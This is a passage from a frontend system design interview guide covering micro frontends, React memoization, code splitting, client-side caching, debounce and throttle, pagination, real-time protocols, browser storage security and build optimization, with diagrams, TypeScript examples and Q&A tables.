| What are the SEO implications of CSR? | CSR sends a blank HTML shell; crawlers may not execute JS. This hurts SEO unless you add SSR/SSG or use dynamic rendering for bots. |
| How does TTFB differ across strategies? | SSG/ISR: ~ms from CDN. SSR: depends on server compute + DB latency. CSR: fast TTFB but slow Time to Interactive (TTI). |

---

## 2. Micro Frontend Architecture

### Overview
Micro Frontend Architecture scales monolithic frontends by splitting the application into independently deployable units, each owned by a separate team. Each MFE can use its own framework and rendering strategy, enabling parallel development without deployment bottlenecks. Module Federation (Webpack 5) is the industry-standard tool for runtime composition.

### Architecture Diagram

```mermaid
flowchart TD
    SHELL["Shell Application\nHost"] --> MFE1["MFE: Product Pages\nSSG — Next.js"]
    SHELL --> MFE2["MFE: Checkout\nSSR — Next.js"]
    SHELL --> MFE3["MFE: Chat\nCSR — React"]
    SHELL --> MFE4["MFE: Analytics\nVue.js"]

    subgraph Options["Integration Approaches"]
        IF["1. iFrame\nhard isolation"]
        WC["2. Web Components\nframework-agnostic"]
        MF["3. Module Federation\nWebpack 5 — recommended"]
        RB["4. Route-Based\nserver-side composition"]
    end

    MF --> SHELL

    classDef shell fill:#0f172a,color:#fff
    classDef mfe fill:#8b5cf6,color:#fff
    classDef opt fill:#1e40af,color:#fff
    classDef rec fill:#22c55e,color:#fff
    class SHELL shell
    class MFE1,MFE2,MFE3,MFE4 mfe
    class IF,WC,RB opt
    class MF rec
```

### Module Federation Configuration

```typescript
// webpack.config.ts — Shell (Host)
import { ModuleFederationPlugin } from 'webpack/container/ModuleFederationPlugin';

export default {
  plugins: [
    new ModuleFederationPlugin({
      name: 'shell',
      remotes: {
        productMfe: 'product@http://localhost:3001/remoteEntry.js',
        checkoutMfe: 'checkout@http://localhost:3002/remoteEntry.js',
      },
      shared: {
        react: { singleton: true, requiredVersion: '^18.0.0' },
        'react-dom': { singleton: true },
      },
    }),
  ],
};

// webpack.config.ts — Product MFE (Remote)
export default {
  plugins: [
    new ModuleFederationPlugin({
      name: 'product',
      filename: 'remoteEntry.js',
      exposes: {
        './ProductPage': './src/ProductPage',
        './ProductList': './src/ProductList',
      },
      shared: { react: { singleton: true } },
    }),
  ],
};

// Shell: lazy-load a remote MFE component
const ProductPage = React.lazy(() => import('productMfe/ProductPage'));

function App() {
  return (
    <React.Suspense fallback={<Spinner />}>
      <ProductPage />
    </React.Suspense>
  );
}
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What problem does MFE solve? | Deployment bottlenecks in large teams — teams deploy independently without coordinating releases. |
| What is Module Federation? | A Webpack 5 feature that lets separately built apps share code at runtime. A "remote" exposes components; a "host" consumes them. |
| What are the downsides of MFEs? | Increased complexity: shared state management across MFEs, duplicate dependencies if `shared` config is misconfigured, version conflicts. |
| How do MFEs communicate? | Via Custom Events, a shared event bus, URL/query params, or a shared federated state module. |
| When would you NOT use MFE? | Small teams or apps — setup complexity outweighs benefits. MFE is for 50+ engineers across multiple independent teams. |

---

## 3. Rendering Performance Optimization

### Overview
Unnecessary re-renders are the primary performance killer in React applications. When a parent component re-renders, all children re-render by default. React's memoization hooks (`React.memo`, `useMemo`, `useCallback`) break this cascade, while profiling tools identify the actual bottlenecks before optimizing.

### Re-render Cascade Diagram

```mermaid
flowchart TD
    PARENT["Parent Component\nstate changes"] -->|"Without memo"| C1["Child A\nre-renders unnecessarily"]
    PARENT -->|"Without memo"| C2["Child B\nre-renders unnecessarily"]
    PARENT -->|"Without memo"| C3["Child C\nexpensive re-render!"]

    PARENT2["Parent Component\nstate changes"] -->|"React.memo"| C4["Child A\nskipped — props unchanged"]
    PARENT2 -->|"React.memo"| C5["Child B\nre-renders — props changed"]
    PARENT2 -->|"React.memo"| C6["Child C\nskipped — stable ref"]

    classDef bad fill:#ef4444,color:#fff
    classDef good fill:#22c55e,color:#fff
    classDef parent fill:#1e40af,color:#fff
    class C1,C2,C3 bad
    class C4,C5,C6 good
    class PARENT,PARENT2 parent
```

### Memoization Patterns

```typescript
// React.memo — prevent child re-render when props are reference-equal
const ExpensiveList = React.memo(function ExpensiveList({ items }: { items: Item[] }) {
  return <ul>{items.map(i => <li key={i.id}>{i.name}</li>)}</ul>;
});

// useCallback — stable function reference across renders
function Parent() {
  const [count, setCount] = React.useState(0);

  // Without useCallback: new function ref on every render → child always re-renders
  // With useCallback: same ref unless deps change
  const handleClick = React.useCallback((id: string) => {
    console.log('clicked', id);
  }, []); // empty deps → created once

  return <ExpensiveList items={items} onItemClick={handleClick} />;
}

// useMemo — cache expensive computation result
function ProductStats({ orders }: { orders: Order[] }) {
  const stats = React.useMemo(() => ({
    total: orders.reduce((sum, o) => sum + o.amount, 0),
    count: orders.length,
    average: orders.length
      ? orders.reduce((s, o) => s + o.amount, 0) / orders.length
      : 0,
  }), [orders]); // recomputes only when orders reference changes

  return <StatsDisplay {...stats} />;
}

// React DevTools Profiler — identify actual bottlenecks
import { Profiler } from 'react';

function onRenderCallback(id: string, phase: 'mount' | 'update', actualDuration: number) {
  if (actualDuration > 16) { // flag renders over 1 frame (16ms)
    console.warn(`Slow render: ${id} took ${actualDuration}ms during ${phase}`);
  }
}

function App() {
  return (
    <Profiler id="ProductList" onRender={onRenderCallback}>
      <ProductList />
    </Profiler>
  );
}
```

### Profiling Tools

| Tool | What It Shows |
|---|---|
| React DevTools Profiler | Flame graph of component render times, which components re-rendered and why |
| Chrome Performance tab | JS execution timeline, long tasks, layout/paint costs |
| Lighthouse | Core Web Vitals score with actionable recommendations |
| Datadog RUM | Real-user render performance in production |

### Interview Talking Points

| Question | Answer |
|---|---|
| When does React re-render a component? | When its state changes, its parent re-renders, or a context it consumes changes. |
| What is the difference between `useMemo` and `useCallback`? | `useMemo` memoizes a computed value; `useCallback` memoizes a function reference. Both take a deps array. |
| When should you NOT use React.memo? | When the component is cheap to render, or when props always change — comparison overhead costs more than re-rendering. |
| What tools do you use to find re-render problems? | React DevTools Profiler (flame graph), Chrome Performance tab, web-vitals library for real-user metrics. |
| What is the "referential equality" problem? | Objects/arrays created inline (`{}`, `[]`) get a new reference each render, so `React.memo` always re-renders even if data is the same — fix with `useMemo`. |

---

## 4. Lazy Loading & Bundle Optimization

### Overview
Lazy loading defers loading non-critical code until it is actually needed, reducing the initial JavaScript bundle size and improving Time to Interactive. Combined with Tree Shaking (removing dead code) and code splitting, it is the primary technique for fast initial page loads in large SPAs.

### Bundle Strategy Diagram

```mermaid
flowchart LR
    ENTRY["Entry Bundle\ncritical path only"] --> VENDOR["Vendor Chunk\nreact, react-dom"]
    ENTRY --> APP["App Core Chunk\nrouting, shell"]
    ENTRY --> LAZY1["Lazy: Admin Panel\nloaded on /admin route"]
    ENTRY --> LAZY2["Lazy: Chart Library\nloaded on demand"]
    ENTRY --> LAZY3["Lazy: PDF Viewer\nloaded on click"]

    classDef critical fill:#22c55e,color:#fff
    classDef lazy fill:#8b5cf6,color:#fff
    class ENTRY,VENDOR,APP critical
    class LAZY1,LAZY2,LAZY3 lazy
```

### Implementation

```typescript
// Code splitting with React.lazy + Suspense
const AdminPanel = React.lazy(() => import('./pages/AdminPanel'));
const ChartDashboard = React.lazy(() => import('./pages/ChartDashboard'));

function Router() {
  return (
    <React.Suspense fallback={<PageSpinner />}>
      <Routes>
        <Route path="/admin" element={<AdminPanel />} />
        <Route path="/charts" element={<ChartDashboard />} />
      </Routes>
    </React.Suspense>
  );
}

// Intersection Observer for image lazy loading
function LazyImage({ src, alt }: { src: string; alt: string }) {
  const imgRef = React.useRef<HTMLImageElement>(null);
  const [loaded, setLoaded] = React.useState(false);

  React.useEffect(() => {
    const observer = new IntersectionObserver(([entry]) => {
      if (entry.isIntersecting) {
        setLoaded(true);
        observer.disconnect();
      }
    });
    if (imgRef.current) observer.observe(imgRef.current);
    return () => observer.disconnect();
  }, []);

  return <img ref={imgRef} src={loaded ? src : undefined} alt={alt} />;
}

// Tree shaking — import only what you need
// Bad: imports entire lodash bundle
import _ from 'lodash';

// Good: imports only debounce — tree-shakeable
import debounce from 'lodash/debounce';

// vite.config.ts — manual chunk splitting
export default defineConfig({
  build: {
    rollupOptions: {
      output: {
        manualChunks: {
          vendor: ['react', 'react-dom'],
          charts: ['recharts'],
          utils: ['date-fns', 'zod'],
        },
      },
    },
  },
});
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is Tree Shaking? | Dead code elimination by bundlers (Webpack, Vite). Removes exports that are never imported. Requires ES module syntax. |
| What is the difference between code splitting and lazy loading? | Code splitting divides the bundle into chunks; lazy loading defers loading those chunks until needed. They work together. |
| How do you handle the loading state during lazy loading? | `React.Suspense` with a `fallback` prop shows a spinner/skeleton while the lazy component loads. |
| What is `loading="lazy"` HTML attribute? | Native browser attribute for images and iframes — defers loading until near the viewport, no JS required. |
| How do you measure bundle size? | `webpack-bundle-analyzer`, `vite-plugin-visualizer`, or `source-map-explorer` to visualize chunk composition. |

---

## 5. API Optimization & Client-Side Caching

### Overview
Excessive network requests degrade performance and overwhelm backend services. Client-side caching with TanStack Query (React Query) reduces redundant API calls using stale-while-revalidate semantics, while GraphQL prevents over-fetching by letting clients specify exactly which fields they need.

### Caching Architecture

```mermaid
flowchart LR
    CLIENT["React Client"] -->|"useQuery('products')"| CACHE["TanStack Query Cache\nin-memory + stale-time"]
    CACHE -->|"Cache HIT\nstale-time not expired"| CLIENT
    CACHE -->|"Cache MISS or stale"| API["API Layer\nREST or GraphQL"]
    API --> SERVER["Backend Services"]
    SERVER --> API
    API -->|"Response stored in cache"| CACHE

    classDef client fill:#22c55e,color:#fff
    classDef cache fill:#8b5cf6,color:#fff
    classDef api fill:#0f172a,color:#fff
    classDef server fill:#1e40af,color:#fff
    class CLIENT client
    class CACHE cache
    class API api
    class SERVER server
```

### TanStack Query Implementation

```typescript
import { useQuery, useMutation, useQueryClient } from '@tanstack/react-query';

// Cache with stale time — avoids redundant network calls
function useProducts() {
  return useQuery({
    queryKey: ['products'],
    queryFn: () => fetch('/api/products').then(r => r.json()),
    staleTime: 5 * 60 * 1000,    // data stays fresh for 5 minutes
    gcTime: 10 * 60 * 1000,      // cache kept in memory for 10 minutes
    refetchOnWindowFocus: false,
  });
}

// Optimistic update + cache invalidation
function useUpdateProduct() {
  const queryClient = useQueryClient();
  return useMutation({
    mutationFn: (product: Product) =>
      fetch(`/api/products/${product.id}`, {
        method: 'PUT',
        body: JSON.stringify(product),
      }),
    onSuccess: () => {
      queryClient.invalidateQueries({ queryKey: ['products'] });
    },
  });
}

// GraphQL — request only needed fields (prevents over-fetching)
const GET_PRODUCT = gql`
  query GetProduct($id: ID!) {
    product(id: $id) {
      id
      name
      price
      # intentionally omit: description, reviews, relatedProducts
    }
  }
`;
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is stale-while-revalidate? | Serve cached (potentially stale) data immediately, revalidate in the background, update UI if data changed. Balances freshness and speed. |
| How does React Query reduce API calls? | Multiple components calling `useQuery` with the same key share one network request — the result is served from cache for all. |
| What is the difference between `staleTime` and `gcTime`? | `staleTime`: how long data is considered fresh (no background refetch). `gcTime`: how long unused cache entries are kept before garbage collection. |
| How does GraphQL prevent over-fetching? | Clients declare exactly which fields they need. Server returns only those fields, unlike REST which always returns the full resource shape. |
| When would you use Redux for server state? | Almost never — React Query is purpose-built for server state (async, cacheable). Redux is for client state (UI toggles, user session). |

---

## 6. Rate Limiting: Debounce & Throttle

### Overview
Debounce and throttle limit the rate of function invocations triggered by high-frequency events (typing, scrolling, resizing). They protect both the client (fewer renders) and the server (fewer API calls) from rapid-fire event storms.

### Debounce vs Throttle Diagram

```mermaid
flowchart TD
    subgraph Debounce["Debounce — waits for silence"]
        DE1["Event fires"] --> DE2["Reset timer 500ms"]
        DE2 -->|"Another event before 500ms"| DE2
        DE2 -->|"500ms of silence"| DE3["Execute function"]
    end

    subgraph Throttle["Throttle — fixed-interval execution"]
        TH1["Event fires"] --> TH2["Execute immediately"]
        TH2 --> TH3["Block for 500ms\nignore events"]
        TH3 -->|"Next event after 500ms"| TH2
    end

    classDef step fill:#8b5cf6,color:#fff
    classDef exec fill:#22c55e,color:#fff
    classDef block fill:#ef4444,color:#fff
    class DE1,DE2,TH1,TH3 step
    class DE3,TH2 exec
```

### Implementation

```typescript
// Debounce hook — wait until user stops typing before firing API call
function useDebounce<T>(value: T, delay: number): T {
  const [debouncedValue, setDebouncedValue] = React.useState(value);

  React.useEffect(() => {
    const timer = setTimeout(() => setDebouncedValue(value), delay);
    return () => clearTimeout(timer);
  }, [value, delay]);

  return debouncedValue;
}

function SearchBox() {
  const [query, setQuery] = React.useState('');
  const debouncedQuery = useDebounce(query, 500); // API fires only after 500ms pause

  const { data } = useQuery({
    queryKey: ['search', debouncedQuery],
    queryFn: () => searchProducts(debouncedQuery),
    enabled: debouncedQuery.length > 2,
  });

  return <input value={query} onChange={e => setQuery(e.target.value)} />;
}

// Throttle hook — limit scroll handler to once per 100ms
function useThrottle<T extends (...args: unknown[]) => void>(fn: T, delay: number): T {
  const lastCall = React.useRef(0);
  return React.useCallback((...args) => {
    const now = Date.now();
    if (now - lastCall.current >= delay) {
      lastCall.current = now;
      fn(...args);
    }
  }, [fn, delay]) as T;
}

function ScrollTracker() {
  const trackScroll = useThrottle((e: Event) => {
    analytics.track('scroll', { y: window.scrollY });
  }, 100);

  React.useEffect(() => {
    window.addEventListener('scroll', trackScroll);
    return () => window.removeEventListener('scroll', trackScroll);
  }, [trackScroll]);
}
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is the difference between debounce and throttle? | Debounce: waits for a pause before executing (good for search). Throttle: executes at most once per interval (good for scroll/resize). |
| Where would you use debounce? | Search boxes, form validation, auto-save — any case where you want to fire only after the user pauses input. |
| Where would you use throttle? | Scroll event handlers, window resize, mouse move — anywhere you want a steady rate during continuous events. |
| Can rate limiting be implemented server-side too? | Yes — API gateways (NGINX, AWS API Gateway) throttle requests per client IP/key. Client + server-side limiting are complementary. |
| What library provides production-ready implementations? | Lodash (`_.debounce`, `_.throttle`) or the `use-debounce` React hook. Both handle cancellation and flush edge cases. |

---

## 7. Pagination: Offset vs Cursor

### Overview
Pagination controls how large datasets are fetched in chunks. Offset pagination is simple but suffers from data drift when new items are inserted. Cursor pagination uses a stable pointer (ID or timestamp) to provide a consistent view, making it essential for real-time feeds and heavily concurrent datasets.

### Comparison Diagram

```mermaid
flowchart TD
    subgraph Offset["Offset Pagination — simple but drifts"]
        OFF1["GET /posts?limit=10&offset=0\nrows 1-10"] --> OFF2["New post added to top"]
        OFF2 --> OFF3["GET /posts?limit=10&offset=10\nrows 11-20"]
        OFF3 --> OFF4["Row 10 now duplicated\nshifted by new post"]
    end

    subgraph Cursor["Cursor Pagination — stable window"]
        CUR1["GET /posts?limit=10\nreturns cursor=ID_10"] --> CUR2["New post added to top"]
        CUR2 --> CUR3["GET /posts?limit=10&after=ID_10\nrows 11-20 stable"]
        CUR3 --> CUR4["No drift\nNew post appears on refresh"]
    end

    classDef bad fill:#f59e0b,color:#fff
    classDef good fill:#22c55e,color:#fff
    classDef neutral fill:#1e40af,color:#fff
    class OFF1,OFF2,OFF3 neutral
    class OFF4 bad
    class CUR1,CUR2,CUR3 neutral
    class CUR4 good
```

### Implementation

```typescript
// Offset pagination — simple, suitable for static/admin data
async function getProducts(page: number, limit = 20) {
  const offset = page * limit;
  return db.query(
    'SELECT * FROM products ORDER BY created_at DESC LIMIT $1 OFFSET $2',
    [limit, offset]
  );
}

// Cursor pagination — stable for live feeds
async function getFeed(cursor?: string, limit = 20) {
  if (cursor) {
    return db.query(
      'SELECT * FROM posts WHERE id < $1 ORDER BY id DESC LIMIT $2',
      [cursor, limit]
    );
  }
  return db.query('SELECT * FROM posts ORDER BY id DESC LIMIT $1', [limit]);
}

// React: infinite scroll with cursor pagination (TanStack Query)
function useFeed() {
  return useInfiniteQuery({
    queryKey: ['feed'],
    queryFn: ({ pageParam }) => getFeed(pageParam),
    getNextPageParam: (lastPage) => lastPage.at(-1)?.id,
    initialPageParam: undefined,
  });
}

function Feed() {
  const { data, fetchNextPage, hasNextPage } = useFeed();
  const { ref, inView } = useInView();

  React.useEffect(() => {
    if (inView && hasNextPage) fetchNextPage();
  }, [inView]);

  return (
    <>
      {data?.pages.flat().map(post => <PostCard key={post.id} post={post} />)}
      <div ref={ref} /> {/* intersection sentinel */}
    </>
  );
}
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is the main problem with offset pagination? | Data drift — if items are added/deleted between requests, pages shift, causing duplicates or skipped items. |
| How does cursor pagination solve this? | The cursor points to a stable position in the dataset. New/deleted items before the cursor don't affect the next page. |
| What makes a good cursor? | An indexed, monotonically increasing value: auto-increment ID, created_at timestamp, or UUID v7. |
| What is the DB performance advantage of cursor? | Cursor queries jump to position using an index; offset forces DB to scan and discard N rows — expensive for large offsets. |
| When would you still use offset pagination? | Admin interfaces with static data where users jump to arbitrary page numbers — cursor pagination doesn't support "go to page 50". |

---

## 8. Communication Protocols

### Overview
Beyond standard HTTP request/response, web applications use three real-time communication patterns. The choice depends on directionality, latency requirements, and infrastructure constraints.

### Protocol Comparison Diagram

```mermaid
flowchart LR
    subgraph LP["Long Polling"]
        LPC["Client"] -->|"Request"| LPS["Server"]
        LPS -->|"Hold until data ready\nor timeout"| LPC
    end

    subgraph WS["WebSockets"]
        WSC["Client"] <-->|"Persistent\nBi-directional\nfull-duplex"| WSS["Server"]
    end

    subgraph SSE["Server-Sent Events"]
        SSEC["Client"] -->|"Single GET request"| SSES["Server"]
        SSES -->|"Stream of events\none-way push"| SSEC
    end

    classDef client fill:#22c55e,color:#fff
    classDef server fill:#1e40af,color:#fff
    class LPC,WSC,SSEC client
    class LPS,WSS,SSES server
```

### Implementation

```typescript
// WebSocket — real-time bidirectional (chat, collaborative editing)
function useWebSocket(url: string) {
  const ws = React.useRef<WebSocket | null>(null);
  const [messages, setMessages] = React.useState<string[]>([]);

  React.useEffect(() => {
    ws.current = new WebSocket(url);
    ws.current.onmessage = (event) => {
      setMessages(prev => [...prev, event.data]);
    };
    return () => ws.current?.close();
  }, [url]);

  const send = React.useCallback((msg: string) => {
    ws.current?.send(msg);
  }, []);

  return { messages, send };
}

// Server-Sent Events — one-way server push (notifications, live feeds)
function useLiveFeed(url: string) {
  const [events, setEvents] = React.useState<string[]>([]);

  React.useEffect(() => {
    const source = new EventSource(url);
    source.onmessage = (e) => setEvents(prev => [...prev, e.data]);
    source.onerror = () => source.close();
    return () => source.close();
  }, [url]);

  return events;
}

// Long Polling — fallback when WS/SSE unavailable
async function longPoll(url: string, onMessage: (data: unknown) => void) {
  while (true) {
    try {
      const response = await fetch(url, { signal: AbortSignal.timeout(30000) });
      const data = await response.json();
      onMessage(data);
    } catch {
      await new Promise(r => setTimeout(r, 1000)); // backoff on error
    }
  }
}
```

### Protocol Decision Guide

| Requirement | Best Protocol |
|---|---|
| Real-time bidirectional (chat, gaming) | WebSocket |
| Server-to-client notifications/feeds | SSE |
| Simple polling, maximum compatibility | Long Polling |
| Occasional updates, REST-friendly | HTTP polling with React Query |

### Interview Talking Points

| Question | Answer |
|---|---|
| What is the difference between WebSocket and SSE? | WebSocket: full-duplex, both sides send. SSE: server-only push over a persistent HTTP connection — simpler and auto-reconnects. |
| When would you choose SSE over WebSocket? | When only the server needs to push (live feeds, notifications). SSE works over HTTP/2, scales better, and reconnects natively. |
| How do WebSockets scale horizontally? | Using a pub/sub broker (Redis, Kafka) so any server instance can receive messages meant for any connected client. |
| What is Long Polling? | Client sends a request; server holds it open until new data is available or timeout occurs, then client immediately reconnects. |
| What is HTTP/2 Server Push vs SSE? | HTTP/2 Push proactively sends resources before the client asks. SSE is application-level streaming after the client subscribes. |

---

## 9. Availability, Accessibility & Consistency

### Overview
Large-scale frontend applications must handle offline scenarios (Service Workers), serve all users including those with disabilities (ARIA, semantic HTML), and maintain visual consistency (Design Systems). Observability through logging and monitoring closes the production feedback loop.

### Architecture Diagram

```mermaid
flowchart TD
    subgraph AV["Availability"]
        SW["Service Worker\ncache assets, offline"] --> CW["Workbox Cache\nStrategies"]
    end

    subgraph AC["Accessibility"]
        SH["Semantic HTML\nheader, nav, main"] --> ARIA["ARIA Attributes\nrole, aria-label"]
        ARIA --> KN["Keyboard Navigation\n+ Screen Readers"]
    end

    subgraph CO["Consistency"]
        DS["Design System\nStorybook, Tokens"] --> CT["Component Library\nshared npm package"]
        CT --> PLAT["Web / iOS / Android\nConsistent UX"]
    end

    subgraph OB["Observability"]
        EL["Error Logging\nSentry"] --> UT["User Tracking\nAnalytics"]
        UT --> IM["Infra Monitoring\nDatadog"]
    end

    classDef av fill:#22c55e,color:#fff
    classDef ac fill:#8b5cf6,color:#fff
    classDef co fill:#1e40af,color:#fff
    classDef ob fill:#f59e0b,color:#fff
    class SW,CW av
    class SH,ARIA,KN ac
    class DS,CT,PLAT co
    class EL,UT,IM ob
```

### Service Worker for Offline Support

```typescript
// workbox-config.js — cache strategies
import { precacheAndRoute, cleanupOutdatedCaches } from 'workbox-precaching';
import { registerRoute } from 'workbox-routing';
import { CacheFirst, StaleWhileRevalidate } from 'workbox-strategies';

cleanupOutdatedCaches();
precacheAndRoute(self.__WB_MANIFEST);

// API responses — stale-while-revalidate
registerRoute(
  ({ url }) => url.pathname.startsWith('/api/'),
  new StaleWhileRevalidate({ cacheName: 'api-cache' })
);

// Images — cache-first
registerRoute(
  ({ request }) => request.destination === 'image',
  new CacheFirst({ cacheName: 'image-cache' })
);
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is a Service Worker? | A JS file running in the background that intercepts network requests and can serve cached responses — enabling offline support and background sync. |
| What is a Design System? | A shared library of components, tokens (colors, spacing, typography), and guidelines ensuring visual/behavioral consistency across products and teams. |
| What is the difference between `aria-label` and `aria-labelledby`? | `aria-label` provides a string label directly; `aria-labelledby` points to an existing visible element's ID to use as the accessible name. |
| What logging/monitoring tools do you use? | Sentry for error tracking, Datadog/New Relic for performance monitoring, Mixpanel/Amplitude for user analytics. |
| What are WCAG levels? | A (minimum), AA (standard requirement), AAA (highest). Most products target WCAG 2.1 AA compliance. |

---

## 10. Browser Storage: Cookies vs LocalStorage vs SessionStorage

### Overview
Browsers provide three client-side storage mechanisms with different size limits, lifetimes, and accessibility. Choosing incorrectly causes both security vulnerabilities and functionality bugs.

### Comparison Diagram

```mermaid
flowchart LR
    subgraph C["Cookies — 4KB"]
        CA["Sent with every HTTP request\nHttpOnly, Secure, SameSite flags\nAccessible by server + client"]
    end
    subgraph L["LocalStorage — 5-10MB"]
        LA["Persists until explicitly cleared\nClient-only\nShared across all tabs"]
    end
    subgraph S["SessionStorage — 5MB"]
        SA["Cleared when tab closes\nClient-only\nIsolated per tab"]
    end

    classDef cookie fill:#ef4444,color:#fff
    classDef local fill:#1e40af,color:#fff
    classDef session fill:#8b5cf6,color:#fff
    class CA cookie
    class LA local
    class SA session
```

### Usage Guide

| Use Case | Recommended Storage |
|---|---|
| Auth session token (server needs it) | Cookie with `HttpOnly`, `Secure`, `SameSite=Strict` |
| User preferences (theme, language) | LocalStorage |
| Multi-step form in progress | SessionStorage |
| Shopping cart (persists across sessions) | LocalStorage |
| CSRF token | Cookie |
| Sensitive data (passwords, PII) | **None — never store in browser** |

```typescript
// Secure cookie setup (Next.js Route Handler)
import { cookies } from 'next/headers';

function setAuthCookie(token: string) {
  cookies().set('session', token, {
    httpOnly: true,       // JS cannot access
    secure: true,         // HTTPS only
    sameSite: 'strict',   // CSRF protection
    maxAge: 60 * 60 * 24 * 7,
    path: '/',
  });
}

// Type-safe LocalStorage hook
function useLocalStorage<T>(key: string, initialValue: T) {
  const [value, setValue] = React.useState<T>(() => {
    try {
      const item = window.localStorage.getItem(key);
      return item ? JSON.parse(item) : initialValue;
    } catch {
      return initialValue;
    }
  });

  const setItem = React.useCallback((newValue: T) => {
    setValue(newValue);
    window.localStorage.setItem(key, JSON.stringify(newValue));
  }, [key]);

  return [value, setItem] as const;
}
```

### Interview Talking Points

| Question | Answer |
|---|---|
| Why use HttpOnly cookies for auth tokens? | HttpOnly prevents JS access, so XSS attacks cannot steal the token. LocalStorage tokens are fully exposed to JS. |
| What is the size limit for cookies? | 4KB per cookie. LocalStorage and SessionStorage are ~5-10MB depending on browser. |
| When does SessionStorage get cleared? | When the browser tab is closed. A page refresh does NOT clear it; a new tab opening the same URL gets a fresh SessionStorage. |
| What is the SameSite cookie attribute? | Controls when cookies are sent with cross-site requests. `Strict`: never cross-site. `Lax`: GET cross-site only. `None`: always (requires `Secure`). |
| Should JWTs be stored in LocalStorage? | No — XSS can steal them. Store in HttpOnly cookies. If LocalStorage is unavoidable, understand and mitigate XSS risks explicitly. |

---

## 11. Front-end Application Optimizations

### Overview
Production-grade applications apply layered optimizations: compatibility shims (polyfills), payload reduction (compression, minification), bundle analysis, and source maps for debuggable production errors.

### Optimization Pipeline

```mermaid
flowchart TD
    SOURCE["Source Code\nTypeScript, SCSS"] --> TS["Transpile\nBabel / SWC / esbuild"]
    TS --> MIN["Minify & Uglify\nTerser"]
    MIN --> CS["Code Split\nWebpack / Vite chunks"]
    CS --> TRS["Tree Shake\nremove dead exports"]
    TRS --> COMP["Compress\ngzip / Brotli"]
    COMP --> CDN["Serve via CDN\nCache-Control: immutable"]

    POL["Polyfills\ncore-js, babel-preset-env"] --> TS

    classDef step fill:#8b5cf6,color:#fff
    classDef output fill:#22c55e,color:#fff
    classDef input fill:#1e40af,color:#fff
    class SOURCE,POL input
    class TS,MIN,CS,TRS,COMP step
    class CDN output
```

### Configuration

```typescript
// vite.config.ts — production optimizations
import { defineConfig } from 'vite';
import react from '@vitejs/plugin-react-swc';

export default defineConfig({
  plugins: [react()],
  build: {
    target: 'es2020',
    minify: 'terser',
    sourcemap: true, // enable for Sentry production debugging
    rollupOptions: {
      output: {
        manualChunks: {
          vendor: ['react', 'react-dom'],
          charts: ['recharts'],
          utils: ['date-fns', 'zod'],
        },
      },
    },
  },
});
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is a polyfill? | Code that implements modern browser APIs for older browsers. e.g., `core-js` adds `Array.prototype.flatMap` for IE11. |
| What is the difference between minification and uglification? | Minification removes whitespace/comments. Uglification renames variables to short names (`a`, `b`). Both reduce file size. |
| What is a source map? | A file mapping minified code positions back to original source lines. Used by browsers and Sentry for readable stack traces in production. |
| What is Brotli vs gzip? | Brotli achieves ~20% better compression than gzip for text files. Supported by all modern browsers via `Accept-Encoding: br`. |
| How do you measure JS bundle impact? | `webpack-bundle-analyzer` or `vite-plugin-visualizer`. Target < 150KB initial JS (gzipped). |

---

## 12. Image Asset Optimization

### Overview
Images are typically the largest assets on a page. A systematic approach — format selection, sizing, compression, CDN delivery, and lazy loading — can reduce image payload by 70–90% with no visible quality loss.

### Optimization Strategy

```mermaid
flowchart TD
    RAW["Original Image\nlarge PNG/JPG"] --> FMT["Format Conversion\nWebP / AVIF"]
    FMT --> SIZE["Size to Minimum\nRequired Dimensions"]
    SIZE --> COMP["Compression\nlossless or lossy"]
    COMP --> CDN["Serve via CDN\nedge cache"]
    CDN --> LL["Lazy Load\nIntersectionObserver"]
    CDN --> SRCSET["srcset Attribute\nresponsive sizing"]

    classDef step fill:#8b5cf6,color:#fff
    classDef output fill:#22c55e,color:#fff
    classDef input fill:#1e40af,color:#fff
    class RAW input
    class FMT,SIZE,COMP step
    class CDN,LL,SRCSET output
```

### Implementation

```typescript
// Next.js Image — handles all optimizations automatically
import Image from 'next/image';

function ProductCard({ product }: { product: Product }) {
  return (
    <Image
      src={product.imageUrl}
      alt={product.name}
      width={400}
      height={300}
      loading="lazy"
      sizes="(max-width: 768px) 100vw, 400px"
      placeholder="blur"
      blurDataURL={product.blurHash}
    />
  );
}

// Manual srcset for non-Next.js apps
function OptimizedImage({ src, alt }: { src: string; alt: string }) {
  return (
    <picture>
      <source srcSet={`${src}?format=avif`} type="image/avif" />
      <source srcSet={`${src}?format=webp`} type="image/webp" />
      <img
        src={`${src}?format=jpg`}
        srcSet={`${src}?w=400 400w, ${src}?w=800 800w, ${src}?w=1200 1200w`}
        sizes="(max-width: 600px) 400px, (max-width: 1000px) 800px, 1200px"
        loading="lazy"
        width={800}
        height={600}
        alt={alt}
      />
    </picture>
  );
}
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What image format should you use in 2025? | AVIF first (best compression), then WebP (wide support), then JPEG/PNG as fallback. Use `<picture>` for format negotiation. |
| Why specify `width` and `height` on images? | Prevents Cumulative Layout Shift (CLS) — the browser reserves space before the image loads. |
| What is a CDN's role in image delivery? | Caches images at edge locations near users. Services like Cloudinary/Imgix also resize and convert format on the fly. |
| What is the `srcset` attribute? | Lets the browser choose the appropriately sized image based on device pixel ratio and viewport size. Prevents 1200px images on mobile. |
| How do you automate image compression? | `imagemin`, `sharp`, or Squoosh CLI compress images as a build step in CI. |

---

## 13. Code Quality Management

### Overview
In large codebases, consistent quality requires automated tooling that enforces standards without relying on manual review. Linters catch style and common errors, tests verify behavior, dependency scans flag vulnerabilities, and performance monitoring tracks regressions.

### Quality Gates Pipeline

```mermaid
flowchart LR
    CODE["Developer Push"] --> LINT["ESLint + Prettier\nstyle + errors"]
    LINT --> TYPE["TypeScript\ntype checking"]
    TYPE --> TEST["Unit Tests\nVitest / Jest"]
    TEST --> E2E["E2E Tests\nPlaywright"]
    E2E --> SCAN["Dependency Scan\nnpm audit / Snyk"]
    SCAN --> A11Y["Accessibility Scan\naxe-core"]
    A11Y --> PERF["Lighthouse CI\nCore Web Vitals"]
    PERF --> MERGE["Merge Allowed"]

    classDef step fill:#8b5cf6,color:#fff
    classDef ok fill:#22c55e,color:#fff
    classDef start fill:#1e40af,color:#fff
    class CODE start
    class LINT,TYPE,TEST,E2E,SCAN,A11Y,PERF step
    class MERGE ok
```

### Configuration

```typescript
